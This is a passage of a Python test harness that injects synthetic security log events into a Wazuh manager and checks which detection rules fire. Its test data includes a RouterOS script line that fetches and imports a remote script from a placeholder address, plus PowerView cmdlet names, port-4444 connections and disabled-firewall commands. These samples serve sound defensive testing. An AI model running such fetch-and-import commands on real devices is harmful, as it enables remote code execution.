              '<Execution ProcessID="1069" ThreadID="1069"/><Channel>Linux-Sysmon/Operational</Channel>'
              '<Computer>%s</Computer><Security UserId="0"/></System>' % (n, 70000 + n, host))
    eventdata = "".join('<Data Name="%s">%s</Data>' % kv for kv in data)
    return {"kind": "text", "location": "/var/log/syslog",
            "event": "Dec 16 10:00:00 %s sysmon: <Event>%s<EventData>%s</EventData></Event>" % (host, system, eventdata)}


def cdb_lists():
    """Each list is looked up by the field's whole value, as written: a key is a whole script block, port or path."""
    return [
        # 100543: malicious-powershell, PowerView's cmdlet names. 115 of its 122 reach 100543 this way: a rule tried
        # before 100541 takes the other 7 (101312, 101313 and 101318 at level 10, stock 91806 at level 3).
        ("script block that is a PowerView cmdlet", scriptblock("Get-DomainController"), "100543", 12),
        ("script block that is another PowerView cmdlet", scriptblock("Invoke-Kerberoast"), "100543", 12),
        ("near miss: the cmdlet with an argument, ends on 100541", scriptblock("Get-DomainController -Domain contoso.local"),
         "100541", 3),
        ("near miss: the cmdlet in lower case, ends on 100541", scriptblock("get-domaincontroller"), "100541", 3),
        ("control: Get-DomainUser stays on 101318, tried before 100541", scriptblock("Get-DomainUser"), "101318", 10),
        ("control: Get-NetUser stays on stock 91806, tried before 100541", scriptblock("Get-NetUser"), "91806", 3),
        # 102503: common-ports, destination ports that don't alert. It hangs on every rule of the group sysmon_event3,
        # so at level 10 it is tried before the level-3 technique rules and stock 92107 (level 4). One address
        # per case: 102502 counts connections to the same one.
        ("connection to a port missing from common-ports", netconn(UPDATER, "198.51.100.7", "4444"), "102503", 10),
        ("technique-tagged connection to a missing port: 102503, tried before 102101",
         netconn(UPDATER, "198.51.100.8", "4444", rule=REMOTE_SERVICES), "102503", 10),
        ("wscript to a missing port: 102503, tried before stock 92107",
         netconn(r"C:\Windows\System32\wscript.exe", "198.51.100.9", "4444"), "102503", 10),
        ("control: technique-tagged connection to port 443 stays on 102101",
         netconn(UPDATER, "198.51.100.10", "443", rule=REMOTE_SERVICES), "102101", 3),
        ("near miss: connection to port 443", netconn(UPDATER, "198.51.100.11", "443"), "none", None),
        ("control: PowerShell to a missing port stays on stock 92101 (level 0)", netconn(PS, "198.51.100.12", "4444"),
         "none", None),
        # 200204: the same list for Sysmon for Linux. It hangs on 200152 at level 10, beside the discards of 200200
        # (level 0, so tried first) and the frequency rule 200203 (one address per case, as above).
        ("Linux: connection to a port missing from common-ports", linux_netconn("/usr/bin/curl", "198.51.100.21", "4444"),
         "200204", 10, "Sysmon - Event 3: Network connection to Uncommon Port by /usr/bin/curl"),
        ("Linux: connection to a missing port from a path with spaces",
         linux_netconn("/opt/Contoso Updater/bin/updater", "198.51.100.22", "8445"), "200204", 10),
        ("near miss: Linux connection to port 443 stays on 200152", linux_netconn("/usr/bin/curl", "198.51.100.23", "443"),
         "200152", 3),
        ("control: the Wazuh agent to a missing port stays on 200200 (level 0)",
         linux_netconn("/var/ossec/bin/wazuh-agentd", "198.51.100.24", "55000"), "none", None),
        ("control: the Zabbix agent to its server (10051) stays on 200200 (level 0)",
         linux_netconn("/usr/sbin/zabbix_agentd", "198.51.100.25", "10051"), "none", None),
        # 200120: bash_profile, shell start-up files
        ("PATH record for /etc/profile", audit_path("/etc/profile"), "200120", 12),
        ("PATH record for /root/.bashrc: 200120, tried before 200121", audit_path("/root/.bashrc"), "200120", 12),
        ("control: a user's .bashrc stays on 200121", audit_path("/home/alice/.bashrc"), "200121", 12),
        ("near miss: a script in /etc/profile.d, ends on 200112", audit_path("/etc/profile.d/proxy.sh"), "200112", 3),
    ]


# ---------------------------------------------------------------------------------------------------
# Sysmon config reload (200070, 200640, 200641): the lines sysmon_config_reload.ps1 writes to the agent's
# active-responses.log, one per step, which the Windows agent reads with log_format syslog
# ---------------------------------------------------------------------------------------------------

RELOAD_LOG = r"[006] (ws02) 10.0.5.32->active-response\active-responses.log"
CONFIG_SHA256 = "5d41402abc4b2a76b9719d911017c5925d41402abc4b2a76b9719d911017c592"
RELOAD_SUMMARY = {"service": "Sysmon64", "service_state": "Running", "sysmon_version": "15.15",
                  "config_sha256": CONFIG_SHA256, "loaded_config_hash": "SHA256=" + CONFIG_SHA256.upper(),
                  "exit_code": 0}


def reload_step(step, status, details, **extra):
    """A line of sysmon_config_reload.ps1: its payload as ConvertTo-Json -Compress writes it."""
    payload = {"group": "SysmonConfigReload", "step": step, "status": status, "details": details,
               "executionTime": "00:00:%02d.%07d" % (nxt() % 60, 4815162)}
    payload.update(extra)
    return {"kind": "text", "location": RELOAD_LOG, "event": json.dumps(payload, separators=(",", ":"))}


def sysmon_config_reload():
    """Active_Response's 600002 matches these lines too, at the same level, but 200070 loads first and takes them."""
    return [
        ("reload summary, completed: 200070, tried before 600002",
         reload_step("Summary", "completed", "Sysmon config reload finished", **RELOAD_SUMMARY), "200070", 3),
        ("Sysmon was stopped and the script started it",
         reload_step("Check Sysmon Service", "restarted", "Service Sysmon64 was Stopped; started it"), "200070", 3),
        ("reload failed: 200640",
         reload_step("Reload Sysmon Config", "error", "Sysmon exited with code 1. Error: configuration file is invalid",
                     exit_code=1, config_sha256=CONFIG_SHA256, sysmon_version="15.15"), "200640", 10),
        ("reload finished with a warning: 200641",
         reload_step("Summary", "warning", "Sysmon config reload finished",
                     **dict(RELOAD_SUMMARY, service_state="StartPending")), "200641", 7),
    ]


# ---------------------------------------------------------------------------------------------------
# Microsoft Defender for Endpoint (109000-109005, 109010-109016): the events
# Office Defender/defender_for_endpoint_*.py write to analysisd's queue
# ---------------------------------------------------------------------------------------------------

# The scripts run from cron on the manager, whose events have the location "microsoft_defender", or on a Linux agent,
# which sends them on as its own. tests/test_defender_for_endpoint.py runs the scripts themselves.
DEFENDER_AGENT = "[007] (soc01) 10.0.5.40->microsoft_defender"
DEFENDER_MACHINE = "4f2c8e1a9b7d6c5e3f1a0b9c8d7e6f5a4b3c2d1e"


def defender_event(query, item, location="microsoft_defender", key="microsoft_defender"):
    return {"kind": "text", "location": location, "event": json.dumps({key: item, "query": query})}


def defender_alert(severity, title):
    """An alert as Defender's GET /api/alerts lists it."""
    n = nxt()
    return {"id": "da638700000000000000_%d" % n, "incidentId": 4100 + n, "severity": severity, "status": "New",
            "investigationState": "Queued", "detectionSource": "WindowsDefenderAv", "category": "Malware",
            "title": title, "alertCreationTime": "2026-12-16T09:00:00.1234567Z", "machineId": DEFENDER_MACHINE,
            "computerDnsName": "ws01.contoso.local", "rbacGroupName": "Workstations",
            "relatedUser": {"userName": "alice", "domainName": "CONTOSO"}}


def office_defender():
    machine = {"id": DEFENDER_MACHINE, "computerDnsName": "ws01.contoso.local", "osPlatform": "Windows11",
               "lastIpAddress": "10.0.5.31", "healthStatus": "Active", "riskScore": "Low", "exposureLevel": "Medium"}
    indicator = {"id": "995", "indicatorValue": "203.0.113.66", "indicatorType": "IpAddress", "action": "Block",
                 "severity": "High", "title": "Known command and control address", "generateAlert": True}
    recommendation = {"id": "va-_-microsoft-_-edge", "productName": "edge", "vendor": "microsoft",
                      "recommendationName": "Update Microsoft Edge", "weaknesses": 3, "exposedMachinesCount": 4}
    score = {"time": "2026-12-16T09:00:00Z", "score": 33.4, "rbacGroupName": "Workstations", "rbacGroupId": 10}
    software = {"id": "microsoft-_-edge", "name": "edge", "vendor": "microsoft", "weaknesses": 3,
                "exposedMachines": 4}
    vulnerability = {"id": DEFENDER_MACHINE + "_edge_131.0.2903.112__CVE-2026-0042", "cveId": "CVE-2026-0042",
                     "machineId": DEFENDER_MACHINE, "productName": "edge", "productVendor": "microsoft",
                     "productVersion": "131.0.2903.112", "severity": "High"}
    investigation = {"id": "63004", "state": "Running", "machineId": DEFENDER_MACHINE}
    return [
        ("High alert", defender_event("alerts", defender_alert("High", "Suspicious PowerShell command line")),
         "109005", 12),
        ("Medium alert", defender_event("alerts", defender_alert("Medium", "Suspicious process injection observed")),
         "109004", 10),
        ("Low alert", defender_event("alerts", defender_alert("Low", "'EICAR_Test_File' malware was prevented")),
         "109003", 5),
        ("Informational alert", defender_event("alerts", defender_alert("Informational", "Suspicious file observed")),
         "109002", 3),
        ("High alert, from the script on a Linux agent",
         defender_event("alerts", defender_alert("High", "Ransomware behavior detected"), DEFENDER_AGENT),
         "109005", 12),
        ("alert of a severity no rule reads (UnSpecified): 109001",
         defender_event("alerts", defender_alert("UnSpecified", "Unexpected behavior observed")), "109001", 3),
        ("indicator", defender_event("indicators", indicator), "109010", 12),
        ("machine", defender_event("machines", machine), "109011", 3),
        ("alert related to the domain",
         defender_event("domain", defender_alert("Medium", "Connection to a custom network indicator")), "109012", 3),
        ("recommendation", defender_event("recommendations", recommendation), "109013", 3),
        ("exposure score of a machine group", defender_event("exposurescore", score), "109014", 3),
        ("software", defender_event("software", software), "109015", 3),
        ("machine vulnerability", defender_event("vulnerabilities", vulnerability), "109016", 3),
        ("a query no rule reads: 109000", defender_event("investigations", investigation), "109000", 3),
        ("near miss: the location and key the scripts used to send, office_defender",
         defender_event("alerts", defender_alert("High", "Suspicious PowerShell command line"), "office_defender",
                        "office_defender"), "not 1090", None),
    ]


# ---------------------------------------------------------------------------------------------------
# YARA (200100-200103): the lines Yara/yara_full_scan.sh writes to a Linux agent's active-responses.log
# ---------------------------------------------------------------------------------------------------

YARA_LOG = "[008] (web01) 10.0.5.50->/var/ossec/logs/active-responses.log"
YARA_RULESET = "/usr/share/yara/yara_base_ruleset_compiled.yar"
# The lines tests/test_yara_full_scan.py's scans must write, which it checks: a scan finds a rule with metadata on a
# path with spaces, a rule without metadata, a rule whose string matches too often (YARA warns), a file it can't read,
# a file too large for the script's memory limit and a file found by its extension; three scans stop before the first
# file.
YARA_LINES = {
    "with meta": 'wazuh-yara: info: With_Meta [description="matches a test marker",author="SOCFortress"] '
                 '/home/alice/report with meta.txt',
    "without meta": "wazuh-yara: info: No_Meta [] /opt/app/no-meta.dat",
    "many matches": 'wazuh-yara: info: Many_Matches [description="matches a string too often"] /root/many.dat',
    "warning": 'wazuh-yara: warning: /root/many.dat: rule "Many_Matches": too many matches for $a, results for this '
               'rule may be incorrect',
    "unreadable": "wazuh-yara: error: /home/alice/locked.txt: could not open file",
    "too large": "wazuh-yara: error: /opt/app/large.dat: could not map the file into memory (YARA error 4), as when it "
                 "is larger than the script's ulimit -v",
    "by extension": "wazuh-yara: info: No_Meta [] /srv/tools/dropper.sh",
    "no ruleset": "wazuh-yara: error: nothing was scanned: cannot load the compiled ruleset %s: could not open file"
                  % YARA_RULESET,
    "source ruleset": "wazuh-yara: error: nothing was scanned: cannot load the compiled ruleset %s: invalid compiled "
                      "rules file." % YARA_RULESET,
    "no yara": "wazuh-yara: error: nothing was scanned: /usr/bin/yara not found",
}


def yara_event(line):
    return {"kind": "text", "location": YARA_LOG, "event": line}


def yara():
    line = YARA_LINES
    # The decoder's sample before the fix: metadata with commas, a URL and a hash, on a path under .git
    p0wned = ('wazuh-yara: info: Hacktool_Strings_p0wnedShell [description="p0wnedShell Runspace Post Exploitation '
              'Toolkit - file p0wnedShell.cs",license="https://creativecommons.org/licenses/by-nc/4.0/",'
              'author="Florian Roth",reference="https://github.com/Cn33liz/p0wnedShell",date="2017-01-14",'
              'hash1="e1f35310192416cd79e60dba0521fc6eb107f3e65741c344832c46e9b4085e60"] '
              '/tmp/atomic-red-team/.git/objects/pack/pack-ac8e332a09d2b8b1b0793d7cafcd1faca4c9f705.pack')
    # Lines Wazuh's generic syslog rules took while 200100 was level 1: 1002 a word such as attack (level 2, no
    # alert), 2501 a failed login
    attack = ('wazuh-yara: info: Attack_Tool [description="finds an attack tool",author="SOCFortress"] '
              '/usr/local/bin/tool')
    failed_login = 'wazuh-yara: info: Login_Kit [description="Failed Login Helper"] /tmp/kit.py'
    # Long metadata: rule 1003 matches a line of 1025 bytes or more, but doesn't alert and lets the other rules try
    hashes = ",".join('hash%d="%s"' % (i, ("%x" % i * 64)[:64]) for i in range(1, 17))
    long_line = 'wazuh-yara: info: Long_Meta [description="a rule with many hashes",%s] /tmp/sample.bin' % hashes
    assert len(long_line) >= 1025, "the long line must be as long as rule 1003's maxsize"
    return [
        ("match of a rule with metadata, on a path with spaces", yara_event(line["with meta"]), "200103", 12,
         "YARA With_Meta detected."),
        ("match of a rule without metadata ([])", yara_event(line["without meta"]), "200103", 12,
         "YARA No_Meta detected."),
        ("match of a rule whose string matches too often", yara_event(line["many matches"]), "200103", 12,
         "YARA Many_Matches detected."),
        ("match in a file found by its extension", yara_event(line["by extension"]), "200103", 12,
         "YARA No_Meta detected."),
        ("match from the decoder's own sample", yara_event(p0wned), "200103", 12,
         "YARA Hacktool_Strings_p0wnedShell detected."),
        ("match whose metadata says attack (rule 1002's words)", yara_event(attack), "200103", 12,
         "YARA Attack_Tool detected."),
        ("match whose metadata reads like a failed login (rule 2501)", yara_event(failed_login), "200103", 12,
         "YARA Login_Kit detected."),
        ("match on a line of 1025 bytes or more (long metadata)", yara_event(long_line), "200103", 12,
         "YARA Long_Meta detected."),
        ("warning: too many matches", yara_event(line["warning"]), "200102", 7,
         "YARA warning: " + line["warning"].split("warning: ", 1)[1]),
        ("error: a file YARA can't read", yara_event(line["unreadable"]), "200101", 5,
         "YARA error: /home/alice/locked.txt: could not open file"),
        ("error: a file too large for the script's memory limit", yara_event(line["too large"]), "200101", 5,
         "YARA error: " + line["too large"].split("error: ", 1)[1]),
        ("error: no compiled ruleset", yara_event(line["no ruleset"]), "200101", 5,
         "YARA error: " + line["no ruleset"].split("error: ", 1)[1]),
        ("error: a source ruleset where the compiled one goes", yara_event(line["source ruleset"]), "200101", 5,
         "YARA error: " + line["source ruleset"].split("error: ", 1)[1]),
        ("error: no YARA", yara_event(line["no yara"]), "200101", 5,
         "YARA error: nothing was scanned: /usr/bin/yara not found"),
        ("a wazuh-yara line of another kind ends on 200100 (level 0)", yara_event("wazuh-yara: debug: scan started"),
         "none", None),
        ("near miss: a match line without the wazuh-yara prefix",
         yara_event(line["with meta"][len("wazuh-yara: "):]), "not 20010", None),
    ]



# RouterOS 7.25.3's own messages, captured from a Cloud Hosted Router, with documentation addresses. remoted passes a
# syslog message on without its <PRI>, from the router's address: remote-log-format=syslog sends a BSD header, the
# default format the topics and the message alone.
MIKROTIK_ROUTER = "192.0.2.1"
MIKROTIK_SSH = "ssh-cmd:admin@192.0.2.10"


def mikrotik_event(message, header=True):
    return {"kind": "text", "location": MIKROTIK_ROUTER,
            "event": "Dec 17 04:02:23 core-rtr " + message if header else message}


def mikrotik():
    m = mikrotik_event
    a = MIKROTIK_SSH
    # A script longer than RouterOS's message: the first part has no closing bracket, the next part no shape at all
    source = "/tool fetch url=http://203.0.113.80/u.rsc dst-path=u.rsc; /import u.rsc; "
    long_add = 'new script added by %s (*7 = /system script add name=upd policy=read,write,test source="' % a
    long_add += (source * 20)[:990 - len(long_add)]
    assert ")" not in long_add[-60:], "the first part of a long message must end without its closing bracket"
    rest = r'line true } }\r\;     \n  :local was false\r\;     \n}\r\;     \n")'
    users = ["admin", "root", "support", "user", "test", "guest", "ubnt", "mikrotik"]
    burst = []
    for i, u in enumerate(users):
        step = m("system,error,critical login failure for user %s from 203.0.113.45 via ssh" % u, header=False)
        burst.append(("login failure %d of 8 from one address" % (i + 1), after(step) if i == 7 else step,
                      "204104" if i == 7 else "204103", 10 if i == 7 else 5))
    burst[-1] += ("MikroTik: repeated login failures from 203.0.113.45, possible break-in attempt",)
    return [
        ("SSH login (syslog format)", m("user admin logged in from 192.0.2.10 via ssh"), "204101", 3,
         "MikroTik: admin logged in from 192.0.2.10 via ssh"),
        ("Winbox login (default format: the topics first)",
         m("system,info,account user netops logged in from 192.0.2.11 via winbox", header=False), "204101", 3,
         "MikroTik: netops logged in from 192.0.2.11 via winbox"),
        ("REST API logout", m("user admin logged out from 192.0.2.10 via rest-api"), "204102", 3,
         "MikroTik: admin logged out from 192.0.2.10 via rest-api"),
        ("the REST API's second login line, without an address, is left alone",
         m("user admin logged in via api"), "not 2041", None),
        ("a login failure (Wazuh's 2501 doesn't take it)", m("login failure for user admin from 203.0.113.44 via ssh"),
         "204103", 5, "MikroTik: login failure for admin from 203.0.113.44 via ssh"),
        ("a login failure on the REST API",
         m("system,error,critical login failure for user nosuchuser from 203.0.113.46 via rest-api", header=False),
         "204103", 5),
    ] + burst + [
        ("WireGuard peer connected (WGscript.rsc), a comment with a space",
         m("wireguard user Bob Laptop logged in from 198.51.100.20"), "204105", 3,
         "MikroTik: WireGuard peer Bob Laptop connected from 198.51.100.20"),
        ("WireGuard peer disconnected",
         m("script,info wireguard user peer3 logged out from 198.51.100.21", header=False), "204106", 3,
         "MikroTik: WireGuard peer peer3 disconnected (last seen at 198.51.100.21)"),
        ("PPTP user logged in", m("pptp,ppp,info,account vpnuser logged in, 10.88.0.2 from 198.51.100.22",
                                  header=False), "204107", 3,
         "MikroTik: VPN user vpnuser logged in from 198.51.100.22, given 10.88.0.2"),
        ("PPTP user logged out", m("vpnuser logged out, 21 1050 458 17 14 from 198.51.100.22"), "204108", 3,
         "MikroTik: VPN user vpnuser logged out after 21 seconds, from 198.51.100.22"),
        ("a PPP status line is left alone", m("pptp,ppp,info <pptp-vpnuser>: authenticated", header=False),
         "not 2041", None),
        ("change made by a scheduled task (no user, no address)",
         m("static dns entry added by scheduler:dns-sync (*3 = /ip dns static add address=192.168.88.23 name=sched.lan)"),
         "204110", 3, "MikroTik: static dns entry added by scheduler:dns-sync"),
        ("change made over the REST API (address ::)",
         m("system,info address list entry added by api:admin@:: (*2 = /ip firewall address-list add "
           "address=203.0.113.7 list=blocked)", header=False), "204110", 3,
         "MikroTik: address list entry added by api:admin@::"),
        ("change made in an SSH session, syslog format with the topics added",
         m("system,info static dns entry added by ssh:admin@192.0.2.10 (*5 = /ip dns static add "
           "address=192.168.88.40 name=int.lan)"), "204110", 3,
         "MikroTik: static dns entry added by ssh:admin@192.0.2.10"),
        ("a logging rule added on the console",
         m("log rule added by console:admin+ct@serial0 (*9 = /system logging add action=remote topics=info)"),
         "204110", 3),
        ("router account added", m("user alice added by %s (*3 = /user add group=read name=alice)" % a), "204111",
         12, "MikroTik: router account alice added by ssh-cmd:admin@192.0.2.10"),
        ("router account's password changed (RouterOS logs no command)", m("user alice changed by %s/action:7 ()" % a),
         "204112", 12, "MikroTik: router account change: user alice changed by ssh-cmd:admin@192.0.2.10/action:7"),
        ("router account moved to the full group",
         m("user alice changed by %s/action:8 (/user set alice group=full)" % a), "204112", 12),
        ("router account removed",
         m("system,info user alice removed by %s/action:10 (/user remove *3)" % a, header=False), "204112", 12),
        ("a group's policies changed over the REST API",
         m("user group ops changed by api:admin@::/action:30 (/user group set ops policy=read,write,test)"), "204112",
         12, "MikroTik: router account change: user group ops changed by api:admin@::/action:30"),
        ("a new group alone gives nobody anything",
         m("user group ops added by %s (*4 = /user group add name=ops policy=read,test)" % a), "204110", 3),
        ("VPN account added",
         m("ppp secret <vpnuser> added by %s (*1 = /ppp secret add local-address=10.88.0.1 name=vpnuser "
           "remote-address=10.88.0.2 service=l2tp)" % a), "204113", 10,
         "MikroTik: VPN account vpnuser added by ssh-cmd:admin@192.0.2.10"),
        ("VPN account's password changed", m("ppp secret <vpnuser> changed by %s/action:16 ()" % a), "204110", 3),
        ("filter rule disabled", m("filter rule changed by %s/action:1 (/ip firewall filter set *1 disabled=yes)" % a),
         "204114", 12,
         "MikroTik: firewall protection taken away: filter rule changed by ssh-cmd:admin@192.0.2.10/action:1"),
        ("filter rule disabled over the REST API",
         m("system,info filter rule changed by api:admin@::/action:5 (/ip firewall filter set *2 disabled=yes)",
           header=False), "204114", 12),
        ("filter rule removed", m("filter rule removed by %s/action:24 (/ip firewall filter remove *3)" % a), "204114",
         12),
        ("raw rule removed", m("raw rule removed by %s/action:67 (/ip firewall raw remove *2)" % a), "204114", 12),
        ("IPv6 filter rule removed", m("filter6 rule removed by %s/action:29 (/ipv6 firewall filter remove *1)" % a),
         "204114", 12),
        ("filter rule enabled again", m("filter rule changed by %s/action:2 (/ip firewall filter set *1 disabled=no)" % a),
         "204115", 7, "MikroTik: firewall change: filter rule changed by ssh-cmd:admin@192.0.2.10/action:2"),
        ("port forward added (NAT)",
         m("nat rule added by %s (*1 = /ip firewall nat add action=dst-nat chain=dstnat dst-port=3389 protocol=tcp "
           "to-addresses=192.168.88.10)" % a), "204115", 7),
        ("mangle rule added",
         m("mangle rule added by %s (*1 = /ip firewall mangle add action=passthrough chain=prerouting)" % a), "204115",
         7),
        ("script added",
         m('new script added by %s (*1 = /system script add name=addx policy="" source="/ip dns static add name=x.lan '
           'address=192.168.88.21")' % a), "204116", 10,
         "MikroTik: script or scheduled task change: new script added by ssh-cmd:admin@192.0.2.10"),
        ("scheduled task added",
         m('new script scheduled by %s (*1 = /system scheduler add interval=1d name=upd on-event="/system script run '
           'addx")' % a), "204116", 10),
        ("script changed (RouterOS puts the verb first)",
         m('changed script settings by %s/action:22 (/system script set addx policy="" source="/log info changed")' % a),
         "204116", 10),
        ("scheduled task changed",
         m("changed scheduled script settings by %s/action:21 (/system scheduler set upd interval=2d)" % a), "204116",
         10),
        ("the first part of a long script, cut before its closing bracket", m(long_add), "204116", 10),
        ("the part RouterOS sends after it is left alone", m(rest), "not 2041", None),
        ("scheduled task removed",
         m("script removed from scheduler by %s/action:31 (/system scheduler remove *1)" % a), "204110", 3),
        ("SOCKS proxy turned on", m("socks config changed by %s (/ip socks set enabled=yes)" % a), "204117", 10,
         "MikroTik: proxy change: socks config changed by ssh-cmd:admin@192.0.2.10"),
        ("web proxy turned on", m("http proxy settings changed by %s (/ip proxy set enabled=yes port=8081)" % a),
         "204117", 10),
        ("SOCKS proxy turned off", m("socks config changed by %s (/ip socks set enabled=no)" % a), "204110", 3),
        ("logging action changed (RouterOS logs no command)", m("log action changed by %s/action:26 ()" % a), "204118",
         10, "MikroTik: logging change: log action changed by ssh-cmd:admin@192.0.2.10/action:26"),
        ("logging rule removed", m("log rule removed by %s/action:74 (/system logging remove *D)" % a), "204118", 10),
        ("near miss: a link coming up", m("interface,info ether1 link up", header=False), "not 2041", None),
        ("near miss: another device's 'changed by' line",
         {"kind": "text", "location": "192.0.2.2", "event": "Dec 17 04:02:23 web01 Password changed by root (uid=0)"},
         "not 2041", None),
        ("near miss: a logging prefix makes the message a program's, which the decoders leave alone",
         m("rtr: user admin logged in from 192.0.2.10 via ssh"), "not 2041", None),
        ("control: sshd's failed password stays on Wazuh's 5760",
         {"kind": "text", "location": "/var/log/auth.log",
          "event": "Dec 17 04:02:23 web01 sshd[2211]: Failed password for root from 203.0.113.9 port 51515 ssh2"},
         "5760", 5),
    ]

def phases():
    aws_main, aws_burst, aws_sweep, aws_dryrun = aws()
    gh_main, gh_clones = github()
    return [
        ("windows", windows()),
        ("active_directory", active_directory()),
        ("aws", aws_main),
        ("aws_console_failures", aws_burst),
        ("aws_denied_sweep", aws_sweep),
        ("aws_dryrun_burst", aws_dryrun),
        ("github", gh_main),
        ("github_bulk_clone", gh_clones),
        ("gcp", gcp_cases()),
        ("google_workspace", google_workspace()),
        ("google_workspace_bruteforce", google_workspace_bruteforce()),
        ("google_workspace_spray", google_workspace_spray()),
        ("google_workspace_takeover", google_workspace_takeover()),
        ("google_workspace_mass_delete", google_workspace_mass_delete()),
        ("google_workspace_consent_wave", google_workspace_consent_wave()),
        ("office365", office365()),
        ("entra", entra()),
        ("claude_desktop", claude()),
        ("sysmon_eid29", sysmon_eid29()),
        ("sysmon_events", sysmon_events()),
        ("misp", misp()),
        ("endpoint_process", endpoint_process()),
        ("endpoint_sysmon_more", endpoint_sysmon_more()),
        ("endpoint_windows_logs", endpoint_windows_logs()),
        ("endpoint_approximations", endpoint_approximations()),
        ("endpoint_linux", endpoint_linux()),
        ("nemesiis_iis", nemesiis_iis()),
        ("nemesiis_host", nemesiis_host()),
        ("nemesiis_sequence", nemesiis_sequence()),
        ("windows_sigma", windows_sigma()),
        ("opencti", opencti()),
        ("abuseipdb", abuseipdb()),
        ("exclusions_event7", exclusions_event7()),
        ("windows_powershell", windows_powershell()),
        ("cdb_lists", cdb_lists()),
        ("sysmon_config_reload", sysmon_config_reload()),
        ("office_defender", office_defender()),
        ("yara", yara()),
        ("mikrotik", mikrotik()),
    ]


# ---------------------------------------------------------------------------------------------------
# Runner
# ---------------------------------------------------------------------------------------------------

def after(step):
    """Mark a step that must reach analysisd only after every earlier step of its phase has been matched."""
    return dict(step, after=True)


def inject(container, steps):
    """inject.py sends a batch 2 ms apart, and analysisd matches rules on several threads, so two events of one batch
    can be matched in either order. A step marked by after() starts a new batch, sent once inject.py has read every
    earlier verdict from archives.json: by then analysisd has stored those events for the if_matched_sid rules."""
    batches = []
    for step in steps:
        step = dict(step)
        if step.pop("after", False) or not batches or len(batches[-1]) == 400:
            batches.append([])
        batches[-1].append(step)
    results = {}
    with tempfile.TemporaryDirectory() as td:
        for batch in batches:
            p = os.path.join(td, "steps.json")
            with open(p, "w") as fh:
                json.dump({"steps": batch}, fh)
            subprocess.run(["docker", "cp", p, "%s:/tmp/rules_steps.json" % container], check=True)
            subprocess.run(["docker", "cp", str(INJECT), "%s:/tmp/rules_inject.py" % container], check=True)
            out = subprocess.run(["docker", "exec", container, PY, "-I", "/tmp/rules_inject.py", "/tmp/rules_steps.json"],
                                 capture_output=True, text=True)
            data = json.loads(out.stdout or "{}")
            if isinstance(data, dict):
                sys.exit("inject.py: %s %s" % (data, out.stderr[-500:]))
            results.update((r["key"], r) for r in data)
    return results


def restart(container):
    subprocess.run(["docker", "exec", container, "/var/ossec/bin/wazuh-control", "restart"], capture_output=True, check=True)
    time.sleep(6)


RULE_FILES = ["Windows_Sysmon/202000-sysmon_lsass_dump_injection.xml", "Active Directory Attacks/202100-ad_kerberos_dcsync.xml",
              "AWS/202200-amazon_aws_cloudtrail_guardduty.xml", "GitHub/202300-github_audit.xml",
              "GCP/202400-gcp_audit_scc.xml", "Google Workspace/202800-google_workspace.xml",
              "Office 365/202500-office365_bec.xml",
              "Microsoft Entra ID/202600-entra_id_risk.xml", "Claude Desktop/202700-claude_desktop.xml",
              "Windows_Sysmon/128101-MITRE_TECHNIQUES_FROM_SYSMON_EVENT29.xml", "MISP/100620-misp.xml",
              "Endpoint Threats/203000-endpoint_threats_windows.xml", "Endpoint Threats/203300-endpoint_threats_linux.xml",
              "Microsoft IIS/204000-iis_nemesiis.xml", "Windows Sigma Rules/300001-win_sigma_rules_builtin.xml",
              "OpenCTI/100623-opencti.xml", "AbuseIPDB/100651-abuseipdb.xml",
              "Office Defender/109000-microsoft_defender.xml", "Windows_Sysmon/200070-sysmon_reload.xml",
              "Yara/200100-yara_rules.xml", "Mikrotik/204100-mikrotik_routeros.xml",
              "Windows_Sysmon/116101-MITRE_TECHNIQUES_FROM_SYSMON_EVENT17.xml",
              "Windows_Sysmon/117101-MITRE_TECHNIQUES_FROM_SYSMON_EVENT18.xml",
              "Windows_Sysmon/121101-MITRE_TECHNIQUES_FROM_SYSMON_EVENT22.xml",
              "Windows_Sysmon/121201-MITRE_TECHNIQUES_FROM_SYSMON_EVENT6.xml"]
# Files tested in part: only the rules in these ranges.
RULE_PARTS = {"Exclusion Rules/900000-exclusion_rules.xml": [(900123, 900145), (900169, 900186)],
              "Windows Powershell/100535-win_powershell_rules.xml": [(100534, 100534), (100543, 100543), (100550, 100550)],
              "Windows_Sysmon/102101-MITRE_TECHNIQUES_FROM_SYSMON_EVENT3.xml": [(102503, 102503)],
              "Sysmon Linux/200150-sysmon_for_linux_rules.xml": [(200204, 200204)],
              "Auditd/200110-auditd.xml": [(200120, 200120)],
              "Windows_Sysmon/sysmon_sensor_health_rules.xml": [(200640, 200641)],
              "Sysmon New Events/109100-win_sysmon_new_events.xml": [(109203, 109208), (109212, 109212)]}


def rule_ids():
    """Every rule that alerts. Level-0 rules leave nothing in archives.json to check, so cases expect "none"."""
    ids = []
    for f in RULE_FILES:
        ids += [i for i, lvl in re.findall(r'<rule id="(\d+)" level="(\d+)"', (REPO / f).read_text()) if lvl != "0"]
    for f, spans in RULE_PARTS.items():
        ids += [i for i, lvl in re.findall(r'<rule id="(\d+)" level="(\d+)"', (REPO / f).read_text())
                if lvl != "0" and any(lo <= int(i) <= hi for lo, hi in spans)]
    return ids


def verdict(want, level, r, description=None):
    rid, got = r.get("rule_id"), r.get("level")
    if r.get("error"):
        return False
    if want == "none":
        return rid is None or got == 0
    if want.startswith("not "):
        return rid is None or not rid.startswith(want[4:])
    return rid == want and got == level and (description is None or r.get("description") == description)


def main():
    ap = argparse.ArgumentParser(description="202000-204118, 300001-300007, MISP, OpenCTI, AbuseIPDB, Defender for "
                                 "Endpoint, YARA, Sysmon Event 29 and 7, Sysmon config reload, PowerShell and CDB list "
                                 "rule tests (run by run_tests.sh)")
    ap.add_argument("--container")
    ap.add_argument("--phase", action="append", help="run only this phase (repeatable)")
    ap.add_argument("--list", action="store_true", help="print the cases and exit")
    args = ap.parse_args()
    selected = [(n, c) for n, c in phases() if not args.phase or n in args.phase]
    missing = sorted(set(rule_ids()) - {c[2] for _, cases in phases() for c in cases})
    if missing:
        sys.exit("rules without a case that must end on them: %s" % ", ".join(missing))
    if args.list:
        for name, cases in selected:
            for title, _, want, level in (c[:4] for c in cases):
                print("%-22s %-8s %-4s %s" % (name, want, level if level is not None else "", title))
        return 0
    if not args.container:
        ap.error("--container is required")
    fails = total = 0
    for name, cases in selected:
        restart(args.container)
        steps = [dict(c[1], key="%s-%d" % (name, i)) for i, c in enumerate(cases)]
        res = inject(args.container, steps)
        print("[%s]" % name)
        for i, case in enumerate(cases):
            title, _, want, level = case[:4]
            description = case[4] if len(case) > 4 else None
            r = res.get("%s-%d" % (name, i), {})
            ok = verdict(want, level, r, description)
            total += 1
            fails += not ok
